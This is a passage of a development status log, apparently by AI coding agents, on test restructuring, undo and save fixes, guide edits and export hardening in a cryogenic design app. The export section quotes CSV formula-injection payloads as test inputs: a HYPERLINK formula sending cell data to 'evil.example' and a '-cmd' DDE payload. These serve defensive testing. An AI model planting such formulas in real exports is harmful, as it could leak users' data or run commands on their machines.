  in `native/tests/fixtures/`, reached through `CRYO_NATIVE_FIXTURES_DIR`).
- `CRYO_PLATE_MATERIALS_MANIFEST`, `CRYO_CONTACT_MANIFEST` and `CRYO_SLICE_PARITY_FIXTURE` now point
  at `${CRYO_NATIVE_FIXTURES_DIR}/…`; the CMake comments and the three test headers are corrected.
  The ctest name `cryostudio::slice_streamlines_parity` is kept.
- `cryostudio::bath_string_parity` deleted: `native/apps/cryostudio/tests/bath_string_parity_test.cpp`
  and its CMake entry. `CRYO_BATH_STRING_MANIFEST` and `CRYO_NATIVE_UI_DIR` were used only there and
  are gone with it. Battery 273 to 272.
- The `src/` copies of the three JSON files are unchanged.

Web (tests only):

- `src/ui/platelab/platePanelModel.test.ts`: the case "the honesty copy is BYTE-IDENTICAL to the
  native panel model" is deleted (nothing but the cross-engine comparison; the six native strings
  are pinned by `cryostudio::plate_panel_model`). **Not done, under the stop rule:** the native
  halves of "leaves voxel resolution unbounded in both panels…" and "BOTH panels drive the option
  from the policy…" are kept. They are the only check that the native ImGui panel in
  `controls_panel.cpp` leaves the voxel field unbounded (`std::nullopt, std::nullopt`, plus the
  "Voxel size must be greater than 0 mm." message) and that it wires the from-cycle drive entry to
  `jetFromCycleAvailability` (`ImGuiSelectableFlags_Disabled`, the tooltip under
  `ImGuiHoveredFlags_AllowWhenDisabled`, the in-panel hint, the advisory's stale-cycle argument).
  `grep -rln "controls_panel.cpp\|AllowWhenDisabled\|Voxel size must be" native --include=*.cpp`
  finds no native test; `cryostudio::plate_panel_model` pins the policy functions only, not the
  panel's use of them. Moving the two pins into a native ctest needs a new native test file, which
  this step does not own. The case names still describe both panels truthfully, so they were not
  renamed.
- `src/engine/coupled/pool.test.ts`: the case "E12gamma (R2): both engines emit the disclosure with
  the SAME conversion sequence" is deleted with its section comment and the now-unused `node:fs`,
  `node:path`, `node:url` imports and `REPO_ROOT`. The native message is pinned by
  `coupled_test.cpp` (five `numberAfter(…, "jet flow from cycle: ")` reads) and
  `results_panel_model_test.cpp:965`.
- `src/engine/plate/transient/version.test.ts` deleted: its one case was the native half.
- `src/store/nativeWorkshopFixture.test.ts` kept: it reads
  `validation/designs/native-workshop-edited.design.json`, a design the native app wrote, and checks
  that the web still reads it (file compatibility, not parity). It reads nothing under `native/`.
- `scripts/export-web-core.mjs`: `POST_EXTRACT_DELETIONS` named the deleted `version.test.ts`, and the
  exporter fails ("manifest drift") when a listed file is not archived; the entry and the header list
  are removed. `EXPECTED_TEST_FILES` still names `pool.test.ts` and `platePanelModel.test.ts`, which
  exist. No count guard in `src/` names a removed test.

Shown to work (native build tree `native/build/dev-linux-gcc`, each file restored after the run;
`git status` clean of the src/ files afterwards):

| Edit | Test | Result |
| --- | --- | --- |
| `native/tests/fixtures/plateMaterials.json` copper `kWmK` 390 to 391 | `app::plate_material` | Failed: `FAIL: manifest[copper]: kWmK exact identity` |
| `native/tests/fixtures/contactMaterials.json` dowsil-340 `kWmK` 0.66 to 0.67 | `plate::contact_materials` | Failed: `FAIL: materials[0] (dowsil-340): kWmK exact identity` |
| `native/tests/fixtures/sliceStreamlines.json` first `worldPos` 0.0035 to 0.0036 | `cryostudio::slice_streamlines_parity` | Failed: `FAIL: slice z@1: worldPos exact` |
| the same edit in `src/domain/plate/plateMaterials.parity.json` | `app::plate_material` | `100% tests passed, 0 tests failed out of 1` |
| the same edit in `src/engine/plate/contactMaterials.parity.json` | `plate::contact_materials` | `100% tests passed, 0 tests failed out of 1` |
| the same edit in `src/ui/platelab/sliceStreamlines.parity.json` | `cryostudio::slice_streamlines_parity` | `100% tests passed, 0 tests failed out of 1` |

Searches:

- `grep -rn "src/" native --include=CMakeLists.txt --include=*.cmake` (third_party and build trees
  excluded): 156 hits, none a path into the repository's `src/`. They are each library's own
  `src/*.cpp` sources and `${CMAKE_CURRENT_SOURCE_DIR}/src` include directories; CoolProp's
  `${COOLPROP_ROOT}/src/…` in `cmake/CoolProp.cmake`; and comments (the "port of
  `src/engine/…ts`" notes in `libs/plate`, `libs/app`, `libs/cycle`, `libs/coupled`, and the new W2
  comments saying nothing reads `src/`). `grep` for `../src` and `${CMAKE_SOURCE_DIR}/..` followed by
  `src` finds nothing.
- `grep -rnE "native/|native-transient|\.\.[/\\]native" src --include=*.test.ts --include=*.test.tsx`,
  comment lines removed: `platePanelModel.test.ts:616` and `:765` (the two kept pins above, both
  `readFileSync` of `controls_panel.cpp`), and `checkLicenses.test.ts` (`native/third_party/…`
  strings inside a synthetic manifest written to a `mkdtempSync` folder; no real native file is
  read). `nativeWorkshopFixture.test.ts` and W1's `freezeGuard.test.ts` read `validation/designs/`,
  not `native/`.

Gates on `2e16d98`:

- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane5 native`: `native build OK`,
  `100% tests passed, 0 tests failed out of 272`, `native ctest gate PASSED`
  (`.gate-logs/native-ctest-20261124-185452.log`).
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane5`: `wincross compile check PASSED`.
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane5 web`: `tsc -b` and `oxlint`
  clean, `Test Files  137 passed (137)`, `Tests  2125 passed (2125)`, `All 48 goldens match. ✓`,
  `web gates PASSED` (`.gate-logs/gates-web-20261124-185452.log`). W1 had 138 files and 2128 tests:
  minus `version.test.ts` (one test) and the two deleted cases.

Left as they were (outside the files this step owns, or product code, which W2 does not change):
comments that still describe the old coupling in `native/libs/app/src/plate_material.cpp:20`,
`native/libs/plate/include/cryo/plate/contact_materials.hpp:16`,
`native/apps/cryostudio/ui/platelab/streamlines.hpp:20`, `src/engine/plate/transient/version.ts:14`,
`src/ui/platelab/bathStringParity.test.ts:6`, `src/ui/platelab/resultsPanelModel.test.ts:1001`, and
the `_comment` of the frozen `src/` JSON files; `scripts/export-web-core-assets/cut-README.md` still
lists `version.test.ts` as excluded (true, since it no longer exists; the asset is sha256-pinned, so
it was not touched). The exporter itself was not run.

#### W2 finish (Linux aarch64, 2026-11-24, same branch; follows the [F] ruling of 2026-11-24)

Code commits `d2fe49a` (native test) and `d1f5851` (web cases and three comments); this entry is the
docs-only evidence commit. The gates ran on `d1f5851`. The first agent's entry above is unchanged.

Native test. `native/apps/cryostudio/tests/controls_panel_wiring_test.cpp`, ctest
`cryostudio::controls_panel_wiring`, labels `cpu;app`. CMake passes
`${CMAKE_CURRENT_SOURCE_DIR}/ui/platelab/controls_panel.cpp` as `argv[1]`; the test links
`cryo_test_support` and uses `cryo::testing::check`. It reads the file as text; its header says it is a
source check, what it pins, why (an ImGui renderer no headless test drives) and that it replaced the
web-side reads on 2026-11-24. Carried over one for one: the voxel regex
`plateNumberField\(ui, "Voxel size", voxelMm,[\s\S]*?"mm"\)` and `std::nullopt,\s*std::nullopt` on its
match; the message needle; and the five whitespace-normalised needles (the three-declaration
conjunct block, the `fromCycleAvail.enabled ? ImGuiSelectableFlags_None : ...Disabled` entry, the
hover-plus-`SetTooltip` pair, the `byCycle || !fromCycleAvail.enabled` hint, the `jetFromCycleDriveNote`
call). The check names are the web case names plus the comment on each needle (the web `expect`s had no
message of their own). `std::regex` ECMAScript handled `[\s\S]*?` on the real file.
`ctest -R controls_panel_wiring`: `100% tests passed, 0 tests failed out of 1`.

Each group fails on a scratch copy (`sed` of controls_panel.cpp into the session scratchpad, the test
run on it; the worktree file was never touched, `git status` clean):

| Change in the copy | Failing line |
|---|---|
| the voxel field's max `std::nullopt` replaced by `1000.0` (the min edit did not match; one limit is enough) | `FAIL: voxel field: min and max are both std::nullopt (voxel resolution unbounded)` |
| error message reworded | `FAIL: voxel field: keeps the error message 'Voxel size must be greater than 0 mm.'` (exit 1) |
| `fromCycleAvail.enabled ?` replaced by `true ?` | ``FAIL: from-cycle drive: the ImGui entry is disabled by the policy's own `enabled` `` |
| `IsItemHovered(ImGuiHoveredFlags_AllowWhenDisabled)` to `IsItemHovered()` | `FAIL: from-cycle drive: the tooltip stays on the disabled entry (...)` |
| hint condition reduced to `byCycle` | `FAIL: from-cycle drive: the in-panel hint is drawn when the entry is disabled or selected` |
| `st.cycleStale` replaced by `false` | `FAIL: from-cycle drive: the advisory is handed the residual conjunct's stand-in (st.cycleStale)` |
| `poolSpecResolved = true;` | `FAIL: from-cycle drive: the panel computes both routing conjuncts and hands them to jetFromCycleAvailability` |

Web. In `src/ui/platelab/platePanelModel.test.ts` the native halves of the two cases are deleted and
the web halves kept. Renamed: "leaves voxel resolution unbounded and delegates safety to engine cell
caps" and "the panel drives the option from the policy, not from a hardcoded flag"; the comment above
the second says where its native half went. No import or helper became unused (`readFileSync`, `path`
and `REPO_ROOT` serve the web halves). `npx vitest run src/ui/platelab/platePanelModel.test.ts`: 32
passed; `tsc -b` clean.

Search of the original task, after the change: `grep -rnE "native/|\.\./native|'native'|\"native\""
src --include=*.test.ts --include=*.test.tsx`, comment lines removed, leaves only `checkLicenses.test.ts`
and `thirdPartyNotices.test.ts`, which write `join(root, 'native', 'third_party')` inside a
`mkdtempSync` temp root (synthetic, no real native file is read), and `faceLoadGuard.test.ts:131`
(`toContain('native')` on a message string). No test reads a path under `native/`.
`nativeWorkshopFixture.test.ts` is kept: its `FIXTURE_PATH` is `validation/designs/native-workshop-edited.design.json`,
not under `native/`; it tests that the web reads a design the native app wrote (file compatibility,
not parity).

Comments (comments only, none of the three files is [F]-owned): `native/libs/app/src/plate_material.cpp`,
`native/libs/plate/include/cryo/plate/contact_materials.hpp` and
`native/apps/cryostudio/ui/platelab/streamlines.hpp` now name `native/tests/fixtures/plateMaterials.json`,
`contactMaterials.json` and `sliceStreamlines.json`, native-owned and copied on 2026-11-24. Comments
under `src/` left alone.

Exporter (`scripts/export-web-core.mjs`). Usage: `--out <dir> --ref <git ref> [--no-verify]`; it
extracts the ref with `git archive`, writes only into `--out` and a sibling manifest log, and
`--no-verify` skips the networked `npm ci`. So it ran offline into the session scratchpad:
`node scripts/export-web-core.mjs --out <scratchpad>/export-out --ref HEAD --no-verify` exits 1 with
`export-web-core: FAIL — golden fixture count drift: 48 cases / 48 expected (43/43 pinned)`. The same
command with `--ref agent/e17-e18-integration` fails the same way, so the failure is not from W2: the
exporter pins 43 goldens (lines 32, 1564) and the tree has 48. It stops before any transform, so the
list edit of the first agent is untested by a run. I did not touch the pin. `grep` of the script and
`scripts/export-web-core-assets/` for `version.test`, `bathString`, `parity.json`, `controls_panel`:
`cut-README.md:35` and `:43` still list `version.test.ts` as excluded (sha256-pinned asset, not
touched); the script's other hits (`bathStringParity.test.ts`, the three `.parity.json` files) name
files that still exist under `src/`, and its two comment transforms match `src/` text this step did
not change; `platePanelModel.test.ts` and `pool.test.ts` appear only in a file list (lines 216, 303).

Gates on `d1f5851`:

- `gates.sh ... native`: `native build OK`, `100% tests passed, 0 tests failed out of 273`,
  `native ctest gate PASSED` (`.gate-logs/native-ctest-20261124-191939.log`). The battery is 273: 272
  after the deleted parity test, plus `cryostudio::controls_panel_wiring`.
- `wincross.sh ...`: `wincross compile check PASSED`.
- `gates.sh ... web`: `Test Files  137 passed (137)`, `Tests  2125 passed (2125)`,
  `All 48 goldens match. ✓`, `web gates PASSED` (`.gate-logs/gates-web-20261124-192103.log`). The counts
  equal the first agent's: only assertions inside two cases were removed.

### W2 merge on Linux aarch64 (2026-11-24)

W2 merged into the integration branch with one [F] commit (a table cell with nested backticks). Gates on the merged tree with that commit:

- Native: 273 tests, all passing in the parallel run; log `.gate-logs/native-ctest-20261124-194201.log`.
- Windows cross-compile (`check-mingw-cross`): passed.
- Web: 137 test files and 2125 tests passed, and all 48 goldens match; log `.gate-logs/gates-web-20261124-194317.log`.

[F] ruling 47 accepts the step, closes Gate W and retires the native file list of ruling 43: from this merge a change confined to `native/` does not need the web gate.

### Phase-1 adversarial review under E17-F1 (2026-11-24, Linux aarch64)

Run on the integration tree with W2 merged (`addbd643`). Four reviewers (document key, undo history, exports, help and rule documents), each followed by a verifier; eight agents, about 1.2 million tokens. The reviewers and verifiers compiled probes against the built libraries and ran them outside the worktree.

| Area | Findings | Confirmed blocking | Confirmed to fix | Refuted | Notes |
|---|---|---|---|---|---|
| Document key (1A) | 3 | 0 | 1 (K1) | 1 (K2) | 1 |
| Undo history (1B) | 4 | 2 (U1, U2) | 1 (U3) | 0 | 1 |
| Exports (1C) | 5 | 0 | 4 (X1 to X4) | 0 | 1 (X5) |
| Help and rules (1D) | 7 | 0 | 3 (H1, H2, H3) | 1 (H4) | 3 (H5, H6, H7) |

[F] ruling 49 gives each finding and its disposition. The fix steps are 1B.7, 1B.8, 1C.7 and 1D.7; E17-F1 closes when they have merged. No reviewer could drive a window or run a `_WIN32` path.

### 1D.1b — The forms stop asking which app (2026-11-24, Linux aarch64, branch `agent/e17/1d.1b-forms-no-web`)

Changes: the `app` dropdown deleted from `usability-report.yml` and `went-back-to-solidworks-ansys.yml`; in `usability-report.yml` the version description lost its last sentence, "For the web app, give the date you used it.", which referred to the web app. Test 4 in `help_docs_test.cpp` (`issueFormCases` only) now checks `findField(fields, "app") == nullptr` and that no line contains "web app" or "browser" (case-insensitive); the required `version` check and all other test 4 checks are unchanged. Tests 1, 2 and 3 untouched. The spec's draft of the forms (docs/specs, 1D) still shows the dropdown; [F] ruling 48 records the difference.

- `grep -rni "web app\|browser\|id: app" .github/ISSUE_TEMPLATE` -> no output.
- `ctest --test-dir native/build/dev-linux-gcc -R help_docs` -> `cryostudio::help_docs ... Passed`.
- Shown to fail: with the dropdown put back in `usability-report.yml` (temporary, restored), the same ctest printed `FAIL: 1D test 4: usability-report.yml has no 'app' field (the web app is no longer offered)` and `FAIL: 1D test 4: usability-report.yml no line names the web app or a browser` (the detail shows the line `- Web app (browser)`); `0% tests passed, 1 tests failed out of 1`.
- `gates.sh ... native` on commit 7eed30eb -> `100% tests passed, 0 tests failed out of 273`, `native ctest gate PASSED`.
- `wincross.sh` -> `wincross compile check PASSED`.
- Web gate not run: nothing under src/, validation/, scripts/ or the package files changed.
- Not seen: the forms rendered on GitHub's New issue page (only possible once the files are on the default branch).

### 1D.7 — Guide and Help corrections after the review (2026-11-24, Linux aarch64, branch `agent/e17/1d.7-guide-help-corrections`)

Changes: `docs/user/getting-started.md` section 3 (H1): the CAD route keeps the coolant, port and run steps; the New cold plate route says the generator sets the water and ports, that **Auto-propose ports**, **Place inlet** and **Place outlet** stay disabled, and that **Detach** comes first to move a port by hand; one line on the even-pass serpentine outlet. Section 4 (H5): the **Link to Plate Lab** step is dropped and replaced by a warning not to tick it after Apply. I dropped it, not moved it: `applyPlateToLoop` writes Q = channel duty and unlinks, and ticking Link (`builder_view_model.cpp`) sets Q to the Plate Lab load total, so no position after Apply keeps the applied duty, and before Apply the link is not needed for the outline. To keep the guide under 900 words I cut "Expect under a minute...", the `.cryostudio.json` sentence, "There is no installer." and the example folder. `releaseName` (H7): returns no name for a control character (below 0x20, DEL, including newline, tab and an embedded NUL) or more than 200 bytes. New function `releaseNameLimitCases` in `help_docs_test.cpp`. H6 left as recorded. The Resolution-check sentence and the template numbers are untouched.

- Shown to fail: with `help_links.cpp` stashed back to HEAD~, `ctest -R help_docs` printed `FAIL: 1D.7 H7: a name with a newline is refused`, `... an embedded NUL ...`, `... a tab or a DEL ...`, `... 201 bytes ...` and `... 900 kB ...`; the cases for exactly 200 bytes and UTF-8 passed.
- Word count: `ctest -R help_docs` first printed `getting-started.md is under 900 words - 977 words`; after the cuts it passed at 900 or less.
- `gates.sh ... native` on commit 9897fc76 (the code commit; this evidence commit is docs-only) -> `100% tests passed, 0 tests failed out of 273`, `native ctest gate PASSED`.
- `wincross.sh` -> `wincross compile check PASSED`.
- Web gate not run: nothing under src/, validation/, scripts/ or the package files changed.
- Not seen (a person must follow the guide in the app): that **Auto-propose ports**, **Place inlet** and **Place outlet** are greyed on a New cold plate until **Detach**; that after **Detach** the steps 3 and 4 work; the even-pass serpentine outlet position after Detach; section 4's outline run end to end, with no **Link to Plate Lab** tick, and that the second **▶ Run** reads the applied duty; the About line and **Copy release line** with a real `RELEASE.json`.

### Wave 24, first merge on Linux aarch64 (2026-11-24)

Steps 1D.1b and 1D.7 (and E18 2F.9) merged into the integration branch, then one [F] commit: two sentences of the getting-started guide (the port buttons stay disabled until Detach; the serpentine remark names Auto-propose ports) and one status cell. Gates on the merged tree with that commit (`3f9f4cf1`):

- Native: 273 tests, all passing in the parallel run; log `.gate-logs/native-ctest-20261124-205303.log`.
- Windows cross-compile (`check-mingw-cross`): passed.
- Web: not run. Nothing under `src/`, `validation/`, `scripts/` or the package files changed ([F] ruling 47).

1B.7, 1B.8 and 1C.7 of the same wave are still in review or being built: the 5-hour usage limit stopped two reviewers, and the wave was resumed.

### 1B.7 — The backing document follows the history and survives a failed save (2026-11-24, branch `agent/e17/1b.7-backing-document`, no pull request yet)

Fixes U1, K1 and H3 of [F] ruling 49. Code commits `c279b7c5` and `81cd6aaa`; this entry is the docs-only evidence commit after them.

- U1: the doc companion (`DocSlice`) holds the backing document's `plate` subtree with every member in its place and the value of `plate.geometry` replaced by a null placeholder, copied and compared on the same `docGeneration_` rule as `nodes`, `edges` and `workshop`. A restore writes it back with the geometry value the document holds now moved into the placeholder; `serializeDesign` then rewrites the geometry's owned members from the restored mesh (`patchGeometry`). The companion's byte estimate counts the plate subtree without the geometry in `otherBytes`; at the 16 MiB bound `trim()` drops the oldest undo entries until the estimate is under it, always keeping one.
- K1: `AppState::serializeDesignCopy()` serializes from a copy of the backing document and touches neither it nor `docGeneration_` (its comment binds 1A.4's autosave to it). `AppState::writeDesignWith(write)` adopts the patched copy only when `write` returns true; `saveDesignFileAtomic` saves through it. Both are new declarations in `app_state.hpp`, recorded in the E17-F1 table.
- H3: the "Document state" block in `CLAUDE.md` and `AGENTS.md` gains the input-revision rule and its sentence on when a commit pushes a step now matches `commitDocumentEdit` and `plateUnchangedCheap`; `diff <(tail -n +2 CLAUDE.md) <(tail -n +2 AGENTS.md)` prints nothing. The mutation-family test makes every row's edit inside a transaction as the shell makes it and asserts `canUndo()` whenever the bytes change. No row failed, so no mutator was found writing a persisted field without its revision. The README section "Editing and undo" now covers Plate Lab and a failed save.

Commands and the output relied on:

- `ninja -C native/build/dev-linux-gcc -j 8`, then `ctest --test-dir native/build/dev-linux-gcc -R 'edit_history|document_revision|project_file_io|window_startup|save_roundtrip'`: `100% tests passed, 0 tests failed out of 5`.
- Each new test fails without the change, shown by a temporary edit in the worktree, rebuilt and run as `native/build/dev-linux-gcc/libs/app/app_edit_history_test`, then restored with `git checkout`:
  - Plate companion off (`kDocParts = 3`): `FAIL: U1 case 1: the save after the undo equals S0 byte for byte`, the same line for cases 2 and 3, `FAIL: U1 case 3: ... with the generator block's unknown key`, and six `FAIL: plate: ...` lines of the helper test.
  - `saveDesignFileAtomic` back on `serializeDesign()`, plate companion on: `FAIL: K1 by value: the next save writes the opened bytes after a failed save` (the undo case alone is also rescued by the plate companion).
  - Both off: `FAIL: K1: the next save after the undo writes the opened file's bytes`, `FAIL: K1: ... with the unknown key` and the by-value line. The control case passes in every run.
  - H3: with `markPlateInputChanged` removed from the voxel-size row, `app_document_revision_test` prints `FAIL: voxelSize: an edit that changes the saved bytes is an undo step (canUndo())`.
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane1 native` on `81cd6aaa`: `native build OK`, `100% tests passed, 0 tests failed out of 273`, `native ctest gate PASSED` (`.gate-logs/native-ctest-20261124-201906.log`).
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane1` on `81cd6aaa`: `[731/731] Linking CXX executable apps/cryostudio/cryostudio_solver_thread_test.exe`, `wincross compile check PASSED` (`.gate-logs/wincross-20261124-202014.log`).
- Web gate not run: nothing under `src/`, `validation/`, `scripts/` or the package files changed.

Not verified: no window was driven, so a save that fails from the File menu, Ctrl+S or the top bar was exercised through `saveDesignFileAtomic` only (1B.8 owns those paths). The geometry of a file whose position tokens are not the app's own form (an integer such as `0` where the app writes `0.0`) comes back after an undone STL import with the app's tokens, the same numbers; the tests use files the app wrote. When the model drops the mesh and the plate is saved, an undo puts the geometry back without unknown keys the geometry object itself carried, because the companion holds no geometry value; no shell action removes the mesh today.

### 1B.8 — A save with a pending transient draft is one step on every path (2026-11-24, branch `agent/e17/1b.8-save-draft-step`, no pull request yet)

Fixes U2, H2 and U3 of [F] ruling 49; K2 is left as the ruling keeps it. Code commit `cf6e4a24`; this entry is the docs-only evidence commit after it.

- U2 and H2: `cryostudio::commitTransientDraftStep(AppState&, const TransientDraftStep&)` in `window_startup.hpp` commits whatever transaction is open (with the frame-end flush when it carries a mark, as `commitDocumentEditFlushed` does), then begins, marks `kTransientDraftStepLabel` ("Edit transient settings"), writes the draft and commits, and reopens the caller's transaction when `transactionOpen` says it was open. A Run committed the draft unmarked (a "Plate edit" step), so Run and every save now share the new label. In `window_app.cpp`, `commitTransientDraftAsStep` wraps it; `ports.writeDesign` (the one write of Ctrl+S, File > Save, the top-bar Save, Save As and a save from the prompt: `document_session.cpp` has the only call, and nothing else calls `saveWindowDesign`) and the transient Run call it. `ShellState::documentEditOpen` is set after buildUi's `beginDocumentEdit` and cleared after the frame-end commit, so the queued Ctrl+S save (after that commit) and the immediate saves (inside the frame's transaction) end in the same history.
- U3: `clearApplyStatusesAfterRestore(PlateLabUiState&)` in `plate_lab_view_model` resets `applyStatus`, `loopApplyStatus` and `evaporatorApplyStatus` and nothing else; the restore lambda calls it after every undo and redo, after the `report.plateChanged` block.
- The README's "Editing and undo" lists `Edit transient settings`, states the exception to "a save is not a step", and says an undo or redo clears the "Applied ..." lines.

Commands and the output relied on:

- `ninja -C native/build/dev-linux-gcc -j 8`, then `ctest --test-dir native/build/dev-linux-gcc -R 'window_startup|plate_lab_view_model' --output-on-failure`: `100% tests passed, 0 tests failed out of 2`.
- The new draft-step tests fail on the pre-change behaviour, shown by a temporary body of `commitTransientDraftStep` that only calls `writeDraft()` (what `writeDesign` and Run did inline), rebuilt and run as `native/build/dev-linux-gcc/apps/cryostudio/cryostudio_window_startup_test`, then restored and rebuilt (the test passes again): 22 `FAIL` lines, among them `FAIL: 1B.8 [Ctrl+S] the top undo step is 'Edit transient settings', got 'Move compressor'`, `FAIL: 1B.8 [Ctrl+S] the first undo keeps the move`, `FAIL: 1B.8 [File > Save] the top undo step is 'Edit transient settings', got 'Plate edit'`, `FAIL: 1B.8 [move and File > Save in one frame] two steps: the move and the draft's commit`, `FAIL: 1B.8 [Ctrl+S] probe5: the undo after Ctrl+S is not the move's`.
- The U3 test calls a function that did not exist before the step; the restore lambda before it reset Plate Lab UI state only under `report.plateChanged`, which an Apply (graph only) never sets.
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane1 native` on `cf6e4a24`: `native build OK`, `100% tests passed, 0 tests failed out of 273`, `native ctest gate PASSED` (`.gate-logs/native-ctest-20261124-210137.log`).
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane1` on `cf6e4a24`: `[25/25] Linking CXX executable apps/cryostudio/cryostudio.exe`, `wincross compile check PASSED` (`.gate-logs/wincross-20261124-210241.log`).
- Web gate not run: nothing under `src/`, `validation/`, `scripts/` or the package files changed.

Not verified: no window was driven. Only a person at the window can confirm the Edit menu's label after each kind of save (Undo Edit transient settings after Ctrl+S, File > Save, the top-bar Save, Save As and a save from the prompt with a pending draft, and after a Run), the title's modified marker (clear after the save, back after undoing the draft's step), and that the "Applied ..." lines go after Ctrl+Z of an Apply. The value of `documentEditOpen` in a prompt save is read from the code (the frame-end commit is skipped while an item is active, so the flag stays true), not observed. The tests emulate the shell's draft with a direct write of `plate.transient`; the draft lowering itself is unchanged.

### 1C.7 — Export corrections after the review (2026-11-24, branch `agent/e17/1c.7-export-corrections`, IN REVIEW)

Built in worktree `/home/jiachengliu/cryo-wt/lane2`, preset `dev-linux-gcc`, from `agent/e17-e18-integration` at `d7c01962`. Code commits `056a7003` (the step) and `fdb2a442` (two test helpers marked `[[maybe_unused]]` after the first wincross run failed on them); this entry is the docs-only evidence commit on top. [F] ruling 49, findings X1 to X5 (`/home/jiachengliu/cryo-baseline/tasks/w24/1C.7-findings.json`). No [F]-owned header changed, so no E17-F1 row.

What the step built:

- **X1, formula cells.** `csvField` (`libs/app/src/csv_format.cpp`) writes a text cell that starts with `=`, `+`, `-`, `@`, TAB or CR with a leading `'`, then applies the RFC 4180 rule to the result. `export_tables.cpp`'s `line()` was the one builder that passed numbers through `csvField`; its cells are now a small `Cell` type, and `num()`/`intCell()` cells are written as they are, so a negative number keeps its sign. `run_record.cpp` and `transient_results_model.cpp` already wrote numbers with `csvNumber` directly and every text cell through `csvField`, so the run-record and sweep CSVs (run labels, ids, errors, `Tj:<label>_K` headers) and the transient `<label>_C` headers are guarded with no change there. `writeStampLines` quotes a piece after a comma inside a stamp value that starts like a formula (the `station` line carries user ids). The format line stays `cryostudio-export-1`, as ruling 49 says.
- **X2, atomic writes.** New `export_write.{hpp,cpp}`: `bool cryostudio::writeExportFileAtomic(const std::string& utf8Path, const std::string& bytes, std::string& error)`, a wrapper over `cryo::app::writeProjectFileAtomic` (unchanged) that drops the word "project" from its error text. `writeExportBytes` (`window_app.cpp`: every menu CSV, the VTK, both PNGs, the sweep CSV) and the `writeExportFile` helpers of `plate_e2e_cli.cpp` and `cycle_cli.cpp` call it. The PNG is encoded to memory (`stbi_write_png_to_func`) and written by `writeExportBytes`, so it takes the same path.
- **X3, cancelled march.** `cryostudio::ui::appendTransientCancelledStamp(CsvStampLines&, bool cancelled, double reachedS, double requestedDurationS)` appends `# cancelled: true; partial; reached_t_s=<v>; requested_duration_s=<v>` after `exported_utc`, only when cancelled. `exportTransientCsv` passes `r.cancelled`, `run.timeS.back()` and `run.submittedConfig.durationS`.
- **X4, the contract.** `git mv docs/specs/drafts/docs/export-formats.md docs/export-formats.md`, then: new "Rules for every file" (the atomic write, the failure outcome, mode 0600 on Linux); the formula rule and the stamp-comma rule in "Rules for every CSV file"; the save-dialog rule; the `cancelled` stamp line; `mixed_exit_T` only when the engine set it, by the result-level phase as the panel does (status line 202); `channel<id>` exit rows and `plate_channel_march` `quality` per channel with the result's phase as fallback (ruling 18; status lines 195 and 202); the transient `engine_version` by ruling 19 (status line 202); `plate_sources` body columns and `depth_cells` (uniform only) as the builder writes them; a new `run_records` section (2E.3 and 2E.7 recorded that the draft had none and that the README linked the draft). 2D.7 had edited the draft directly, so its split rows came over with the move. Header comments of `run_fingerprint.hpp`, `export_field_vtk.hpp`, `export_tables.hpp`, `csv_format.hpp` and `ui/export_menu_model.hpp`, and the app README's sweep paragraph, now cite `docs/export-formats.md`. Historical records (briefs, status entries, rulings) keep the draft path.
- **X5, POSIX save dialog.** `win32_dialog.{hpp,cpp}`, non-Windows branch only: `zenitySaveArgs(defaultName, filters)` (adds `--confirm-overwrite` after `--save`) and `withDefaultExtension(path, defaultExt)` (appends `.<ext>` when the last path component has no `.` past its first character). `saveFileDialog` uses both. The `_WIN32` branch is unchanged.
- **Docs.** App README: one paragraph after the File > Export paragraph. `docs/RELEASE-NOTES.md`: one Unreleased entry.

Tests:

- `app::csv_format`: the six formula characters, the review's `=HYPERLINK(...)` label and `@SUM(1+1),"q"` with LF, `=` not first, a leading space, a lone leading quote, `csvNumber(-273.15)` = `-273.14999999999998` and `csvInt(-7)` = `-7` unchanged, three stamp-value cases.
- `cryostudio::export_tables`: a contact label `=HYPERLINK(...)` with negative power and temperatures (`contact,"'=HYPERLINK(""http://evil.example/?""&A1,""click"")",-5,,-73.149999999999977,...`), a body id `@body`, a placement key `+key`, a summary `T_max` of `-73.149999999999977` and a warning note `-cmd|' /C calc'`. Every earlier pinned row of the test passes unchanged, as do `cryostudio::export_e2e_plate`, `cryostudio::export_e2e_cycle`, `app::run_record`, `cryostudio::sweep_panel_model` and the sweep e2e tests: no pinned export changed a byte.
- `cryostudio::export_write` (new): a missing directory (false, error set without "project", nothing created); a new file and an overwrite, with a NUL and a `0xFF` byte kept; a failing overwrite into a directory made 0555 (skipped as root) and one cut off by `RLIMIT_FSIZE` at 4096 bytes with `SIGXFSZ` ignored, the reviewer's case: the earlier bytes kept and only the target name left in the directory.
- `cryostudio::file_dialog` (new): the export dialog's argv pinned, the design Save As argv without `--filename`, eight extension cases.
- `cryostudio::transient_results_model`: a finished march's lines and file byte-identical to the plain stamp; a cancelled one gets the line after `exported_utc` with the rows unchanged; `%.17g` and an empty non-finite value.

Headless check of the review's demonstration, from a scratch directory with the reviewer's `inj.design.json` (`cryostudio --open inj.design.json --plate-use-sample --run-plate --export-dir out --export-time 2026-01-01T00:00:00Z`): `out/plate_sources.csv` line 11 reads `estimate,"'=HYPERLINK(""http://evil.example/?""&A1,""click"")",,1600,,7.007412986755412,...`. Then under `trap '' XFSZ; ulimit -f 100` the same command printed `plate-e2e: export write failed for 'out/temperature_field.vtk': cannot write temporary file: File too large`; `out/temperature_field.vtk` stayed 144294 bytes, `cmp` against the earlier copy matched, and `out` held no temporary file. (The command exits 1 in both runs because this design gives a Critical warning, `solve degraded (ok=1 critical=1 ...)`, as before the step.)

Gates, on `fdb2a442`:

- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane2 native`: `native build OK`, `100% tests passed, 0 tests failed out of 275`, `native ctest gate PASSED (log: .gate-logs/native-ctest-20261124-202053.log)`.
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane2`: `wincross compile check PASSED` (log `.gate-logs/wincross-20261124-202050.log`). The first run, on `056a7003`, failed on two unused POSIX-only helpers in the new tests under `-Werror`; `fdb2a442` fixes them.
